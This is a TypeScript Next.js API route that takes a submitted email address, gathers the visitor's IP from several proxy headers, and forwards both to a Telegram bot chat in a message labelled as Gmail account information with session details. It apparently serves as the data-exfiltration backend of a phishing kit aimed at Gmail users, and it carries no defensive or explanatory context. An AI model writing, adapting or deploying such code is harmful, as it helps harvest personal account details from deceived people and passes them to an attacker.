import { NextResponse } from "next/server";
import axios from "axios";

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

let visitorCounter = 0;

function formatTimestamp(date: Date = new Date()): string {
  const months = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
  ];
  const month = months[date.getMonth()];
  const day = date.getDate();
  const year = date.getFullYear();
  let hours = date.getHours();
  const minutes = date.getMinutes().toString().padStart(2, "0");
  const ampm = hours >= 12 ? "pm" : "am";
  hours = hours % 12;
  hours = hours ? hours : 12;
  return `${month} ${day}, ${year} ${hours}:${minutes} ${ampm}`;
}

export async function POST(request: Request) {
  try {
    let body: Record<string, any> = {};
    try {
      body = await request.json();
      console.log("BODY", body);
    } catch {
      // Body is optional or empty
    }

    let ip =
      body.ip ||
      request.headers.get("x-client-ip") ||
      request.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ||
      request.headers.get("cf-connecting-ip") ||
      request.headers.get("fastly-client-ip") ||
      request.headers.get("true-client-ip") ||
      request.headers.get("x-real-ip") ||
      request.headers.get("ip") ||
      "";

    const visitorNumber =
      body.visitorNumber || body.visitor_number || ++visitorCounter;
    const visitorId =
      body.visitorId ||
      body.visitor_id ||
      crypto.randomUUID().replace(/-/g, "") +
        crypto.randomUUID().replace(/-/g, "");
    const formattedDate = formatTimestamp(new Date());

    // Format the message exactly as specified
    const message = `GMAIL EMAIL ADDRESS
─────────────────────────

 ACCOUNT INFORMATION
👤 Email: <code>${body.email}</code>

🔑 SESSION INFO
• Visitor Number: #${visitorNumber}
• Visitor ID:
<code>${visitorId}</code>
─────────────────────────
⏰ ${formattedDate}`;

    // Send the message to Telegram
    await axios.post(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: "HTML",
      },
    );

    return NextResponse.json({ message: "Notification sent" }, { status: 201 });
  } catch (error) {
    console.error(error);
    return NextResponse.json(
      { error: "Failed to send notification" },
      { status: 500 },
    );
  }
}
